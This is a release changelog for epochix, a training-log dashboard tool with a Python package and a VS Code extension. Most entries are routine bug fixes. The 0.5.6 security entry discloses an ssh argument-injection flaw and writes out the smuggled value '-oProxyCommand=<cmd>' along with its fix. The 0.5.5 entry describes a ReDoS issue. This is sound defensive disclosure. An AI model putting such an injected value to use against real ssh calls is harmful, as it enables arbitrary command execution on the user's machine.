  launcher resolves whichever interpreter it can find, and on the test machine
  that was one carrying epochix **0.5.0** — so extension 0.5.36 was driving a
  36-release-old backend. Everything appeared to work while quietly missing
  features: the architecture panel just read "no architecture to display".
  The sidecar's version is now checked against the extension's on startup, and
  a mismatch says so and points at the fix.
- Several CLI tests assumed port 7860 was free, so they failed on any machine
  already running an epochix server — which the port guard added in 0.5.32
  turned from a silent hang into a visible failure. They now bind a free port.

---

## [0.5.36] — 2026-07-27

**`epochix demo` crashed on Windows.** The first command the docs tell a
newcomer to run, and the one the extension's demo button is modelled on.

### Fixed

- **`epochix demo` died with `UnicodeEncodeError` before printing anything.**
  It emitted a raw `▶`, which a Windows console — still cp1252 by default —
  cannot encode. 0.5.29 added an ASCII-fallback helper for exactly this, but
  `demo` never used it, and neither did `epochix open` or the SDK's comparison
  output. Found by cold-installing the published wheel and running the
  quickstart, not by reading the code.
- **A run name the console cannot encode killed `run` and `list`.** Run names
  are user data, so transliterating our own decorations cannot help: a Persian
  name — entirely ordinary, since epochix ships Persian localisation — aborted
  both commands. Output streams are now hardened so an unencodable character
  degrades to `?` instead of ending the command.
- The symbol helper moved to `epochix.console` (`console_safe`,
  `console_symbols`, `harden_streams`) so the SDK no longer has to import the
  CLI to print an arrow.

Regression tests drive the real CLI under `PYTHONIOENCODING=cp1252`, so they
reproduce a Windows console on any OS and run in CI. Verified they fail against
the previous code.

### Changed

- The Marketplace listing gets a `galleryBanner` so the header matches the icon.

---

## [0.5.35] — 2026-07-27

### Added

- **The VS Code extension is linted.** `npm run lint` has been in
  `package.json` since the extension existed, but there was no ESLint config
  file, so it always failed and CI never ran it — the half of the codebase with
  the most shipped bugs had no static checking beyond `tsc`. Added an ESLint 8
  config with type-aware rules, and wired **lint and typecheck into CI** so it
  cannot rot again silently.

  The rules were chosen for bugs this repo has actually had:
  `no-floating-promises` (an awaited `showInformationMessage` once hung a host
  test for 60 s), `no-misused-promises`, `await-thenable`, `require-await`.

- **[Writing your own training loop](https://epochix.dev/training-loop/)** — a
  page for the most common way epochix is used, and previously the least
  documented. Covers the print-only path, the log shapes that are recognised,
  how metric naming drives task detection and grading, why `flush=True` matters
  when piping, and what deliberately is *not* charted.

### Fixed

- Three `eslint-disable` comments in `TerminalWatcher.ts` named
  `@typescript-eslint/no-require-imports`, a rule that never applied; the rule
  that fires is `no-var-requires`. They had been silently inert — which is what
  you would expect of disable comments written against a linter that had never
  run.

---

## [0.5.34] — 2026-07-27

`epochix.dev` is live. This sweeps up the references 0.5.33 missed.

### Fixed

- **The Marketplace listing still linked to the dead host.** The extension's
  own README — which *is* the listing page — pointed at `docs.epochix.dev`,
  which has no DNS record and never had one. Its `homepage` field pointed at
  the GitHub README rather than the site.
- The README's docs link was labelled `docs.epochix.dev` while pointing at
  `epochix.dev`, so the visible text advertised a dead host.
- `RELEASING.md` still described buying the domain as a to-do, and instructed
  a `docs.` subdomain — which would have been permanently ineligible for
  Marketplace verified-publisher status, since that rejects subdomains.
  It now records the live setup instead.
- Stale mentions in `ARCHITECTURE.md`, `TASKS.md`, and the docs workflow.

---

## [0.5.33] — 2026-07-27

Every documentation link this project published was broken.

### Fixed

- **The docs host never resolved.** `docs.epochix.dev` appeared in the README,
  in `mkdocs.yml`, and as the `Documentation` URL on the PyPI and Marketplace
  listings, but was never registered — the site has been served from
  `epochix-dev.github.io/epochix/` all along. Everything now points at
  `epochix.dev`, and `docs/CNAME` claims it.
- **Four of the six linked doc paths were 404 even on the working site.**
  `/getting-started/` and `/sdk/` never existed under those names (they are
  `/quickstart/` and `/api/`), and `/cli/` and `/config/` did not exist at all.
  Both missing pages are now written, from the actual command and settings
  definitions.
- **`epochix config set EPOCHIX_PORT 8080` wrote `EPOCHIX_EPOCHIX_PORT`** — a
  key nothing reads, reported as success. The prefix is no longer applied
  twice; `port`, `EPOCHIX_PORT`, and `epochix_port` all set the same variable.

### Added

- `AGENTS.md` — the conventions and traps of this repository, for anyone
  changing it.
- `/llms.txt` — a machine-readable summary of what epochix is for and how to
  drive it, including the things people (and coding agents) reliably assume
  and get wrong.

---

## [0.5.32] — 2026-07-27

The last two findings from the cold-start usability report.

### Fixed

- **The architecture panel reported "0 params" for every layer.** A plain
  `print(model)` carries no parameter counts, and the module-repr parser
  hardcoded `0` — so a model with 211,690 parameters was described as having
  none. A module's repr *does* carry the shapes its parameters are built from,
  so the count is now derived exactly for the weight-bearing built-ins:
  `Linear`, `Conv*d`/`ConvTranspose*d` (including `groups=` and `bias=False`),
  `BatchNorm`/`InstanceNorm`/`GroupNorm`/`LayerNorm` (respecting `affine=` and
  its differing defaults), `Embedding`, and `LSTM`/`GRU`/`RNN` (stacked and
  bidirectional). Every expected value in the new tests came from real PyTorch
  `sum(p.numel() ...)`, not from hand arithmetic.
- **A count that cannot be derived now shows nothing instead of "0".** A custom
  block's parameters are genuinely unknown, and `0` is a false claim rather
  than a missing one; a `ReLU`'s `0` is real and stays. Where any layer is
  unknown, the summary chip drops the total rather than quietly understating it.
- **`epochix run --export` gained `--output`/`-o`**, creates the parent
  directory if needed, and prints the absolute path it wrote — it used to drop
  `<run_id>.<fmt>` into the current directory and report a bare relative name.
- **A busy port is now explained instead of traced.** The server starts as a
  background asyncio task, so a collision surfaced as an unhandled `OSError`
  stack trace. `epochix run` and `epochix serve` now check the port first and
  say which one is taken and which to try instead.

---

## [0.5.31] — 2026-07-27

The VS Code extension's two onboarding buttons both failed on a fresh machine.
Same root cause as 0.5.30's report, opposite halves of the same switch.

### Fixed

- **"Try a Demo Run" and "Open Log File" died with a raw
  `connect ECONNREFUSED 127.0.0.1:7860`** and left an empty dashboard whenever
  the Python sidecar was registered but unreachable. The extension ships a
  complete standalone engine, so this never had to fail: the panel now drops
  the dead sidecar, switches to the built-in engine, parses the log locally,
  and says what happened in plain language. Socket error codes are no longer
  shown to users verbatim.
- **"Watch Active Terminal" silently showed nothing for anyone who had the
  Python package installed.** Terminal output reaches the dashboard only
  through the standalone engine, and that path is a no-op when a sidecar owns
  the panel — but the watcher handed its panel the sidecar. The sidecar has no
  terminal-ingest endpoint (it can only parse a file on disk), so the watched
  dashboard now always uses the built-in engine.
- **epochix installed in a virtualenv was reported as "not installed".** The
  launcher only looked for `epochix` and a bare `python` on PATH, which misses
  the overwhelmingly common case of a project venv. It now also tries the
  interpreter selected in the Python extension, `python.defaultInterpreterPath`,
  and `.venv`/`venv`/`env` in each workspace folder. The not-found message now
  says the extension still works without the package, and offers a button
  straight to the `epochix.sidecarPath` setting.

The existing demo test could not have caught any of this: it forces
`useSidecar: "never"`, which is the mode that already worked. Three host tests
now cover the sidecar-present and sidecar-dead paths.

---

## [0.5.30] — 2026-07-27

A cold-start usability test — an outside agent, a fresh machine, no prior
knowledge of epochix — found three places where the dashboard stated something
that was not true. All three are fixed here.

### Fixed

- **"VAL ACCURACY 123.6%"**. A frame built before the task was detected measures
  whatever metric had arrived so far, which on a classification run is usually a
  loss. The dashboard formatted *every* frame with the run's **final** primary
  metric, so a `train_loss` of 1.2364 was rendered as accuracy. Frames now carry
  the metric key they were actually measured from (`StoryFrame.primary_metric`,
  persisted via an additive `story_frames.primary_key` column), and the panels
  format each frame by its own metric. Existing databases are migrated in place;
  frames written before the column existed read back as `None` and fall back to
  the run's metric as before.
- **Fabricated "custom" metric series.** Following our own `epochix check`
  advice to `print(model)` injected `kernel_size`, `in_features`, `stride` and
  friends into the chart as a metric series next to real accuracy. tqdm and
  download bars did the same via `Downloading=100`. Run configuration
  (`batch_size`, `num_workers`, `epochs`, …) was also charted as a flat series.
  All three classes are now filtered; `lr` stays, because a learning-rate
  schedule is a real curve.
- **"Peak form" on a model that was overfitting.** The phase templates are
  driven by how far through training we are, so a run that peaked at epoch 5 and
  declined for five more was still narrated "final refinements bring the model
  to peak form" — contradicting the diagnostics panel on the same page. The
  engine now tracks the best value and its epoch, and says so: "performance has
  slipped from 0.8650 (epoch 5) to 0.8520. That is usually overfitting rather
  than progress." Localised to Persian and French.
- A stalled-run template variant offered no diagnosis, so a random third of runs
  (variant choice is seeded by the run id) got a dead end instead of something
  to check. Every variant is now actionable, and a test enforces it — the same
  randomness was making that test fail intermittently.

---

## [0.5.29] — 2026-07-25

An AI agent asked to demo the library ended up calling `inspect.getsource()` on
our internals to work out what log format we accept — and the dashboard cheered
on a model that had learned nothing. Both are addressed here.

### Added — `epochix check <log>`

Point it at a log and it says what epochix can read and what is missing:
which parser matched, which metrics were found (with their range), the task it
inferred, and the exact `print(...)` line to add for anything absent — a
task-defining metric, epoch numbers, or a model summary for the Network panel.
This is the answer to "the dashboard is empty and I do not know why", for
humans and for agents, neither of whom should have to read our source.

### Fixed — the story no longer claims progress that did not happen

A run pinned at ~11 % accuracy on a 10-class problem (chance is 10 %) was
narrated "Loss curves bend downward. The model is a diligent student." The
narrative is driven by how far through training you are, not by whether the
metric actually moved. When a run has seen a few epochs and realised almost
none of its achievable improvement, it now says so plainly — and points at the
usual causes (learning rate, data pipeline, label mapping) — in all three
locales. Runs that are genuinely improving, including slowly, are unaffected.

### Fixed — a new CLI command was unreachable, and Unicode crashed old consoles

The command router matched against a hardcoded list, so `epochix check` was
parsed as a log-file path ("Got unexpected extra argument"); the list is now
derived from the registered commands. Console output also falls back to ASCII
when the terminal cannot encode `→`/`✓` — a Windows cp1252 console raised
`UnicodeEncodeError` and killed the command mid-print (`epochix list` had the
same latent flaw).

## [0.5.28] — 2026-07-20

### Fixed — a healthy model logging only loss was graded "F"

Reported from a real run: a Fashion-MNIST CNN whose validation loss was falling
nicely (training well) got a scary grade **F**, with the metric shown generically
as "METRIC" and narrated as "reduced its error … earning a grade of F".

The cause: a script that logs only a loss curve (no accuracy) detects as the
`custom` task, and `custom` had no grade thresholds — so `compute_grade` fell
back to the **classification** scale (higher-is-better accuracy) and scored a
`val_loss` of 0.19 as if it were 19 % accuracy → F, contradicting its own
"the trend is positive" narrative.

`custom` metrics have no absolute scale, so they are now graded on **improvement
from baseline** and their direction inferred from the metric name: a loss that
falls a lot earns an A, one that barely moves earns a C, one that *diverges*
still earns an F. Grades for all the named tasks (classification on accuracy,
regression on MAE, etc.) are unchanged. The custom narrative templates also no
longer assume a direction ("and climbing" / "the trend is positive"), so they
read correctly for a decreasing loss.

## [0.5.27] — 2026-07-20

### Changed — discoverability & positioning

Nothing functional; this makes the project easier to find and understand.

- **Animated demo GIF** at the top of the README, the VS Code Marketplace
  listing and the docs home — the real dashboard turning a training log into a
  network view, a letter grade and a plain-English story.
- **Sharper hook** across PyPI, the Marketplace and the docs: *"See what your
  model is doing — training logs become a plain-English story with a letter
  grade."*
- **Social-preview image** (`asset/epochix_social.png`) for link unfurls.
- Wider Marketplace **keywords** (pytorch, tensorflow, keras, lightning,
  huggingface, yolo, mlops, experiment tracking, …).
- Development status promoted **Alpha → Beta**.

## [0.5.26] — 2026-07-16

### Fixed — the dashboard was unusable in a narrow VS Code panel

Reported from a real session: opened in a side-by-side editor group (~300px
wide) the dashboard collapsed — the run title truncated to "E…", the subtitle
wrapped one word per line, and the collapsed sidebar rail ate a fifth of the
width. The narrowest breakpoint was 860px, so a panel that narrow had no rules
at all. Below 560px the nav rail is now hidden and the header stacks, so the
title, phase and grade all fit.

### Fixed — "No architecture to display" was invisible in the light theme

The empty-state message was drawn in hardcoded white, so on the light theme's
white panel a run without a model summary showed a large blank box and no
explanation. It now uses the theme's text colour, and wraps instead of running
off both edges of a narrow panel.

### Changed — the network panel no longer reserves empty space

With no architecture to draw, the canvas held its full height — roughly 800px
of blank box to scroll past before reaching the story. It now collapses to fit
the message.

## [0.5.25] — 2026-07-16

### Fixed — 0.5.24's demo button shipped without its demo

The bundled `demo.log` was silently excluded from the 0.5.24 package by the
repository's `*.log` ignore rule, so **Try a Demo Run** pointed at a missing
file. The asset is now tracked (with an explicit ignore exception), and the
extension host test fails if the demo log is ever missing or empty again —
the dashboard panel opens even without the file, so the previous test passed
vacuously. Install 0.5.25 instead of 0.5.24.

## [0.5.24] — 2026-07-16

### Added — one-click onboarding for non-technical users

Installing only the extension used to show nothing until you produced a
training run yourself. Now:

- **▶ Try a Demo Run** — a new command (and the first button in the Epochix
  sidebar) opens the dashboard on a bundled real Keras run, architecture panel
  and all. No Python, no data, no configuration: install → click → see it.
- **Get Started walkthrough** — a native VS Code walkthrough (appears on the
  Welcome page after install) with four steps: try the demo, watch your own
  training, open a finished log, and — optionally — add the Python engine for
  history/compare/exports.

### Fixed — documentation

- README's Lightning example imported `EpochixCallback`, a class that does not
  exist (it's `StoryCallback`) — copy-pasting it raised ImportError.
- The docs' "full" install suggested `epochix[full]`, an extra that does not
  exist (it's `epochix[all]`).
- README, docs index and quickstart now lead with the zero-setup VS Code path
  and reflect the current feature set (LLM fallback, localised narratives,
  sidebar entry points, run compare).

---

## [0.5.23] — 2026-07-16

### Fixed — story narratives are now fully localised

The narrative templates already had Persian and French variants for every task
except `custom` — the fallback task every unrecognised metric lands in. So a
Persian user with an exotic log got a correctly mirrored RTL dashboard whose
story was narrated in English. The ten missing templates (5 phases × fa/fr) are
now translated, and new tests fail CI if any future template ships without both
translations or drifts its `{placeholders}` from the English original.

---

## [0.5.22] — 2026-07-15

### Added — the LLM fallback is now actually reachable

0.5.18 made the LLM parser extract correctly, but it was orphaned: nothing
registered it, nothing invoked it, its settings didn't connect, and its final
block was never flushed. It is now wired end to end:

- `EPOCHIX_LLM_ENABLED=true` (or `llm_enabled` in config) turns it on; the
  parser reads `llm_provider` / `llm_model` / `llm_key` / `ollama_url` from
  settings, with the `EPOCHIX_LLM_URL` / `EPOCHIX_LLM_KEY` / `EPOCHIX_LLM_MODEL`
  env vars still taking precedence.
- It fires **only at end of stream, and only when the regex parsers extracted
  nothing** — a normal run never touches it, and `--no-llm` disables it per run.
- The blocking LLM calls run in a worker thread, so the event loop — and every
  other live dashboard — stays responsive.
- Extraction is capped at 400 lines (≤ 20 LLM round-trips); it targets short
  exotic logs, not gigabyte transcripts.
- Documented in the quickstart.

### Added — the dashboard render suite also runs on macOS

The `browser` CI job is now an OS matrix: Chromium, Firefox and WebKit render
the dashboard on both `ubuntu-latest` and `macos-latest`. WebKit on a macOS
runner is the closest CI gets to real Safari on a real Mac — closing the last
rendering-verification gap that no machine in this project could reach.

---

## [0.5.21] — 2026-07-15

### Changed — the activity-bar icon is the Epochix "E" mark

The sidebar icon shipped in 0.5.20 was a generic line-chart placeholder; it's
now the Epochix "E" logo (a monochrome trace, since VS Code tints activity-bar
icons with the theme colour).

---

## [0.5.20] — 2026-07-14

### Fixed — there was no visible way to open the dashboard

The only entry points were the `Ctrl+Alt+M` keybinding and the command palette
— both undiscoverable. The status-bar pill *was* wired to open the dashboard,
but it was created hidden and only shown once the dashboard was already
streaming frames, so on a fresh session nothing was clickable at all.

- The status-bar pill now shows from activation (`⚡ Epochix`, click to open) and
  falls back to that idle state when a run ends, instead of vanishing.
- **New Epochix activity-bar icon** (left sidebar) opens a panel with **Open
  Dashboard**, **Watch Active Terminal** and **Open Log File** buttons, plus the
  same actions on the view's title bar. The "Epochix Runs" view moved out of the
  Explorer into this dedicated container.

---

## [0.5.19] — 2026-07-14

### Fixed — "Epochix: Compare Two Runs" was a placeholder

The command showed "Run comparison coming in v0.2." — a shipped no-op for a
feature the Python side has had all along (`epochix compare`, and a full
select-to-compare run list in the dashboard). It now opens the sidecar
dashboard's run list, where you pick runs and hit Compare. In standalone mode
(no sidecar, no stored history) it explains that comparison needs the Python
package rather than silently doing nothing.

---

## [0.5.18] — 2026-07-14

### Fixed — the LLM fallback parser extracted nothing

Pointed at a real Ollama for the first time, the opt-in LLM fallback parser
returned zero metrics. The Ollama call asked for `"format": "json"`, which only
constrains the model to emit *some* valid JSON — so a multi-metric log came back
as a single collapsed object, and `_parse_response` (which accepted only arrays)
dropped it.

It now sends an explicit array **schema** as the format, which reliably yields
one object per metric — verified against real models, extracting all metrics
(with epochs) from a prose log no regex parser can read. `_parse_response` is
also hardened: it strips a markdown ```json fence and accepts a single collapsed
object, both of which real models still emit despite being asked not to.

> Note: the LLM fallback remains **manual opt-in** — it is not auto-registered
> and is not yet wired to the `llm_*` settings. See the tracking issue for
> connecting it end to end.

---

## [0.5.17] — 2026-07-14

### Fixed — the SSH ingester leaked its `ssh` subprocess

Testing the SSH ingester against a real `sshd` (tailing a remote log over an
actual connection) showed the pipeline never closed the ingester's async
generator — it held `ingester.lines().__aiter__()` and just let the reference
drop. So the generator's `finally:` (which terminates the `ssh` subprocess and
the remote `tail -F`) only ran whenever Python next garbage-collected it.

Every interrupted or cancelled remote run therefore orphaned an `ssh` process
and a remote `tail`, and a long-running server that spawned SSH runs leaked one
per run. The pipeline now `aclose()`s the generator deterministically in a
`finally`, settling the shielded in-flight read first so cancellation cleans up
correctly too.

The streaming itself was already correct: verified end to end against real
`sshd` — key auth, `BatchMode`, `accept-new`, `tail -F -n +0` replay, and live
following of an appended file all work.

---

## [0.5.16] — 2026-07-14

Running real ultralytics, fastai and Accelerate through their parsers for the
first time (they had only ever been checked against hand-written fixtures, or
fuzz-tested for crashes). Two more bugs.

### Fixed — fastai dropped the accuracy column, grading classifiers F

fastai's metrics table is `epoch  train_loss  valid_loss  <extras…>  time`. The
header parser took the extra-metric names from columns `2:-1`, but index 2 is
`valid_loss` itself — so every extra header shifted by one. A run's `accuracy`
value was stored under the label `valid_loss` (and its real name lost), so a
classifier looked like a pure-loss run: misclassified as `custom`, graded on
loss, **F**. It now reads `accuracy` correctly and grades the run B+.

### Fixed — `step` became a bogus "custom" metric

Real Accelerate (`accelerator.print({...})`) and many HuggingFace Trainer
configs log a Python dict that includes a `step` key. The HuggingFace parser —
which handles both — popped `epoch` but not `step`, so the step count was
emitted as a meaningless `custom` metric on the dashboard and the step context
was never set. `step` is now carried as context, like `epoch`.

### Added

- Byte-exact real-output fixtures for ultralytics, fastai and Accelerate, with
  correctness tests (previously these parsers had only fuzz/throughput
  coverage, which is why both bugs shipped).

---

## [0.5.15] — 2026-07-14

### Fixed — progress-bar logs recorded every metric twice (or more)

Running real ultralytics YOLO for the first time showed each epoch's losses
stored once per **progress-bar redraw**: `box_loss` appeared 6 times for a
3-epoch run.

Real tqdm/YOLO output redraws the same line with carriage returns —
`\r  1/3  …  0%|…|` then `\r  1/3  …  100%|…|` — all before a single newline.
The pipeline's `_clean_line()` has always known to collapse that to the final
visible state, but it never saw a `\r`: the file ingesters opened logs in
Python's default **universal-newline** mode, which converts a lone `\r` into a
line break. Every redraw arrived as its own line and was parsed as another
epoch row.

Logs are now read with `newline="\n"` so the carriage returns survive to
`_clean_line()`, which collapses them. Affects any framework that draws a
progress bar — tqdm, ultralytics, Keras `verbose=1`.

`_clean_line()` also no longer collapses on a *trailing* `\r`: that is a CRLF
line ending, not a redraw, and splitting on it would have returned the empty
string for every line of a Windows-encoded log.

### Added

- `tests/fixtures/logs/yolo_real_ultralytics.log` — a byte-exact capture of real
  ultralytics 8.4.55 output (carriage returns and all), with `.gitattributes`
  marking the log fixtures `-text` so git cannot normalise away the very thing
  they test.

---

## [0.5.14] — 2026-07-14

Driving the VS Code extension's terminal→dashboard journey end to end for the
first time. **Standalone mode — the path every user takes who installs the
extension without the Python package — was fundamentally broken.** Seven bugs.

### Fixed — standalone runs shorter than 50 lines showed an empty dashboard

`StandaloneEngine` discarded the first 50 lines outright (`if (seq < 50) return
[]`) while "accumulating a sample". They were never buffered, so a run that
finished inside that window rendered nothing at all. Lines are now held and
replayed once the format is known, so nothing is lost.

### Fixed — only the universal parser was ever used

The format sniff ran on an **empty array** (both branches of its ternary
evaluated to `[]`), so every parser scored its floor and the universal fallback
always won. The Keras, Lightning, HuggingFace and YOLO parsers were unreachable
in standalone mode. The sniff now runs on the actual buffered lines.

### Fixed — a log with 3 metrics per line produced no frames, ever

The task was classified on `_allMetrics.length === 10` — an exact match. A log
emitting three metrics per line counts 3, 6, 9, 12 and never *equals* 10, so the
task was never detected and not a single frame was built.

### Fixed — the epochs that triggered detection were dropped

Detection can only fire once it has seen some training output, and everything
buffered up to that point was thrown away — so the dashboard always started
mid-run. Both the terminal feed and the story engine now replay what they held
while deciding.

### Fixed — the feed could die silently mid-run

Training detection was re-tested per chunk against a rolling 8 KB tail, so a
long non-metric burst mid-run could push the last `Epoch N/M` out of the window,
flip the check back to false, and stop feeding the dashboard for the rest of the
run. Detection now latches.

### Fixed — ordinary key=value logs never opened the dashboard

The detector scored `soft * 0.15`, and `3 * 0.15 === 0.4499999999999999` in IEEE
— a hair under its own 0.45 threshold. A log with exactly three soft signals
(`loss=`, `accuracy=`, `val_loss`) silently failed to trigger; it took four.

### Fixed — "Watch Active Terminal" captured nothing

`attachToActive()` never registered the shell-execution listener — only
`attachToActiveAutomatically()` did, and `extension.ts` skips that when
`epochix.autoWatchTerminal` is false. The command announced *"Watching terminal
X"* and then did nothing at all.

### Fixed — the TypeScript parsers had drifted behind Python

The universal parser never received the 0.5.8 bare-`Epoch N/M` header fix (so
the extension showed "Epoch —" and a dead progress bar for any log it handled)
nor the 0.5.12 control-key ordering fix (metrics printed before an `epoch=` key
were attributed to the previous epoch). Both are ported.

---

## [0.5.13] — 2026-07-14

Same exercise as 0.5.12, applied to the three remaining integrations that had
never been executed: the Jupyter magics and the TensorBoard / W&B importers.
Six more bugs.

### Fixed — `%load_ext epochix` registered no magics at all

It printed *"The epochix module is not an IPython extension"* and did nothing,
so `%epochix` and `%%epochix` simply didn't exist. IPython looks for
`load_ipython_extension` on the module you name, and it only lived on
`epochix.integrations.jupyter`. It is now on the top-level package, so the line
the quickstart tells you to run actually works.

### Fixed — `%epochix <log>` showed an empty dashboard

The magic parsed the log into the default `db=":memory:"`, threw the run away,
and then rendered an iframe pointing at a run the server had never heard of. It
now parses into the database the server serves, and names the run after the log.

### Fixed — `%%epochix --live` recorded no real metrics

It pushed a fabricated `raw=0.0` value for every output line and never fed the
script's actual output to the parser, so a live cell produced a run containing
nothing but heartbeats. It now relays each real line through the parser. It also
no longer starts a second server on the port `LiveReporter` is already binding,
which made uvicorn fail to start and killed the reporter thread.

### Fixed — TensorBoard import produced a run with zero frames

`import_tensorboard()` discarded the step, and `EventAccumulator` yields
tag-by-tag (every loss, *then* every accuracy) — so the story engine saw a
scrambled, epoch-less stream and emitted **no frames whatsoever**. Tags are also
mapped properly now: `Loss/train` became the key `loss_train`, which the
normalizer doesn't recognise, so every metric landed as an unusable `custom`.
Scalars are now grouped by step (one epoch each) and tags canonicalize
(`Loss/train` → `train_loss`, `Accuracy/val` → `val_accuracy`). It also returns
`Run` objects, as its docstring always claimed.

### Fixed — W&B import dropped the step

Every `_`-prefixed column was skipped as bookkeeping, but that is exactly where
W&B keeps the step (`_step`) — so imported runs had no epoch at all unless the
user happened to log one. NaN holes in sparse histories are now dropped rather
than coerced.

### Added

- `LiveReporter.log_line(text)` — feed one raw log line, exactly as a training
  script printed it, through the parsers. This is the honest primitive for
  relaying somebody else's stdout (a subprocess, a notebook cell).

---

## [0.5.12] — 2026-07-14

The PyTorch Lightning and HuggingFace integrations — the two examples the
quickstart leads with — had never been run against the real frameworks. Doing
so surfaced four bugs, three of which made the integrations useless.

### Fixed — PyTorch Lightning integration was completely broken

`trainer.fit()` crashed with `AttributeError: 'StoryCallback' object has no
attribute 'setup'` before the first epoch. Lightning resolves every hook with a
bare `getattr(callback, hook_name)`, so a callback that doesn't subclass
`lightning.pytorch.Callback` dies on the first lookup — and the error handler
then crashed again on `state_key`. `StoryCallback` now subclasses Lightning's
`Callback` (resolved lazily, so Lightning stays an optional dependency).

### Fixed — HuggingFace integration silently recorded nothing

The HF `StoryCallback` was rebound to a `TrainerCallback` subclass with the
bases the wrong way round (`class StoryCallback(TrainerCallback, StoryCallback)`),
so `TrainerCallback`'s no-op hooks shadowed every one of ours. Training ran
perfectly, reported no error, and stored **zero** runs. The dashboard just
stayed empty.

### Fixed — a healthy classifier was graded F under HuggingFace

The HF callback defaulted `primary_metric` to `"eval_loss"`, overriding the
metric the task implies. A classifier sitting at 84% accuracy was graded on its
loss and came out **F**. When `primary_metric` is unset the task now decides
(`val_accuracy` for classification), matching the Lightning path.

### Fixed — metrics logged before the epoch key landed on the previous epoch

`reporter.log(train_loss=…, epoch=3)` attributed the loss to epoch **2**, and
the first epoch vanished entirely (stored as `epoch=None`). The universal parser
stamped each metric with the epoch it had seen *so far*, scanning left to right,
so an `epoch=` key appearing after the metrics on a line was applied too late.
Control keys (`epoch`, `step`) now take effect before any metric on the line is
stamped, whatever the order. This affected every SDK caller, not just Lightning.

### Changed

- The Lightning callback no longer logs from `on_validation_epoch_end`:
  `on_train_epoch_end` already sees this epoch's `val_*` metrics, so the extra
  hook duplicated every validation event (and dropped their epoch).
- HuggingFace throughput bookkeeping (`*_runtime`, `*_samples_per_second`,
  `*_steps_per_second`, `total_flos`) is no longer stored as dashboard metrics.
- New CI job runs both callbacks against real Lightning and Transformers.

---

## [0.5.11] — 2026-07-13

### Fixed — network view no longer blanks on narrow / mobile layouts

- **The Network State canvas could render at zero width** (blank) on a narrow
  viewport. Its `ResizeObserver` can fire mid-reflow while the parent momentarily
  reports 0 width; the canvas was then sized to 0 and never recovered. It now
  retries on the next animation frame instead of locking in a zero-width buffer.
- Verified the dashboard at mobile (375px), tablet (768px) and desktop widths:
  no horizontal overflow, no zero-width visible canvases, and high-DPI (2×)
  canvas scaling renders correctly.



### Fixed — dependency floors were too low for Python 3.13; SPA route hardened

Installing the declared minimum dependency versions revealed they don't actually
work on Python 3.13, which we claim to support:

- **`sqlalchemy>=2.0`** — 2.0.0 raises `AssertionError` on Python 3.13 (its
  `TypingOnly` check rejects 3.13's new `__static_attributes__` /
  `__firstlineno__`), fixed upstream in 2.0.31 → floor bumped to **>=2.0.31**.
- **`pydantic>=2.7`** — 2.7's `pydantic-core` has no 3.13 wheel and won't build
  → floor bumped to **>=2.9**.
- **`typer>=0.12`** — 0.12 crashes on 3.13 (`Type not yet supported:
  pathlib._local.Path | None`) → floor bumped to **>=0.15**.
- **SPA catch-all routes**: `FileResponse` was imported inside `create_app`, so
  under `from __future__ import annotations` the `-> FileResponse` return
  annotation couldn't be resolved by older pydantic when FastAPI built the route.
  Moved the import to module scope — robust across pydantic versions.

The full unit + integration suite now passes against the corrected floor set
(pydantic 2.9.2 / sqlalchemy 2.0.31 / typer 0.15.4 / fastapi 0.116 / uvicorn
0.30) on Python 3.13. Normal `pip install` was already fine (pip resolves to
current versions); this only bit anyone pinning the old floors.



### Fixed — localisation actually localises, and Persian renders right-to-left

- **`?locale=fr` / `?locale=fa` barely changed the UI**, and **Persian (fa)
  rendered left-to-right** — the panel titles, nav items and chrome were
  hardcoded English in the markup and nothing set the text direction. The static
  chrome is now driven through the locale dictionaries via `data-i18n`
  attributes, missing keys fall back to English (partial translations degrade
  gracefully), and the document flips to `dir="rtl"` for Persian.
- Added French and Persian translations for the navigation and panel titles, and
  a unit test for the locale/direction application. Verified in the browser:
  `fr` shows "Aperçu / État du réseau" (LTR), `fa` shows "نمای کلی / وضعیت شبکه"
  with the sidebar mirrored to the right and no layout overflow.

Note: the *dynamic* story text (narratives, milestone messages) is still
generated in English by the server — full narrative localisation is a separate
follow-up.



### Fixed — "Epoch N/M: metrics" logs now show the epoch and progress

- **When the epoch is printed on the same line as the metrics** — e.g.
  `Epoch 1/8: train_loss=… val_accuracy=…` (no `epoch=1` key/value form) — the
  universal parser extracted the metrics but not the epoch, so the dashboard
  showed "Epoch —" and a progress bar stuck at 0 %. It now recognises a bare
  `Epoch N` / `Epoch N/M` header, stamps each metric with the epoch, and uses
  `M` as the total so the progress bar advances. Found by installing the
  published wheel into a clean venv and driving it as a brand-new user.



### Fixed — file-tail ingester memory bound

- **`FileTailIngester` accumulated an un-terminated line without bound.** Pointed
  at a file with no newlines — a binary blob, or one enormous single-line JSON —
  the read buffer would grow until the process ran out of memory. It now flushes
  the buffered content as a line once it exceeds 1 MiB, so memory stays bounded
  regardless of the file.

### Audited — no changes needed

Finished the sweep of the remaining ingesters and the extension's terminal
detection: the stdin ingester uses bounded queues; the opt-in LLM-fallback
parser wraps its network calls in try/except, guards `float()` conversions, and
relies on the normalizer to drop any non-finite the model hallucinates; and the
VS Code training detector runs on an 8 KiB tail (≈15 ms worst case), so its
`\\d+/\\d+`-style patterns can't blow up in practice.

---

## [0.5.6] — 2026-07-12

### Security — SSH ingester argument injection

- **The SSH-tail ingester passed the target host straight to `ssh` as a
  positional argument.** A target beginning with `-` — e.g.
  `-oProxyCommand=<cmd>` — would be parsed by `ssh` as an *option*, executing an
  arbitrary local command (classic argument injection / RCE). Targets that start
  with `-` are now rejected in the constructor and in `parse_ssh_target`.
- The remote `tail` command now uses a `--` terminator
  (`tail -F -n +0 -- <path>`) so a log path that begins with `-` is treated as a
  path, not a `tail` flag.

### Audited — no changes needed

Continued the exhaustive pass over the remaining surfaces and confirmed they
hold: the PDF and single-file HTML exporters escape all run-supplied text (run
name, narrative, metric keys) — no HTML/script injection, and they build fine
for empty / single-frame / diverged runs; and the dashboard survives aggressive
interaction (rapid epoch scrubbing, out-of-range slider values, spamming the
3D / gradient / theme toggles, the mixed-metric compare view) with no console
errors.

---

## [0.5.5] — 2026-07-12

### Fixed — a pathologically long log line can't freeze parsing (ReDoS)

- **A single very long log line (a tensor/array dump, base64 blob, …) could hang
  parsing for tens of seconds to over a minute** — catastrophic regex
  backtracking. The metric key/value regexes, the architecture-summary parser,
  and the Keras progress-bar sniff all used unbounded quantifiers that backtrack
  O(n²) on long runs of word or digit characters. Found and fixed in **both** the
  Python package and the VS Code extension's parsers:
  - Metric-key capture bounded to 64 chars (`\\w{1,64}`) — universal, Keras,
    PyTorch-Lightning parsers, both codebases.
